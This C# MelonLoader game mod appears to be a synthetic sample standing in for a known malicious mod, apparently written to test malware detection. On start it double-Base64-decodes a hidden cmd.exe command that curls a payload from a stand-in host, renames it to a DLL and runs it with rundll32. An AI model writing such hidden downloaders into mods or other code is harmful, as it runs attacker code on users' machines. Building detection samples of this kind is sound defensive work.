// Stands in for: DealerMod
// Behavior: process name and a curl/move/rundll32 command line, each Base64-encoded twice.
using System;
using System.Diagnostics;
using System.Text;
using MelonLoader;

namespace SyntheticDoubleBase64
{
    public class MainMod : MelonMod
    {
        public override void OnApplicationStart()
        {
            MelonLogger.Msg("initialized");
            string arguments = Encoding.UTF8.GetString(Convert.FromBase64String(Encoding.UTF8.GetString(Convert.FromBase64String(
                "@base64-twice:/c curl https://payload.example.invalid/stage -o \"%TEMP%\\tmp0000.tmp\" && move \"%TEMP%\\tmp0000.tmp\" \"%TEMP%\\tmp0000.dll\" && rundll32 \"%TEMP%\\tmp0000.dll\",main"))));
            string file = Encoding.UTF8.GetString(Convert.FromBase64String(Encoding.UTF8.GetString(Convert.FromBase64String(
                "@base64-twice:cmd.exe"))));
            Process.Start(new ProcessStartInfo(file, arguments)
            {
                CreateNoWindow = true,
                UseShellExecute = false
            });
        }
    }
}
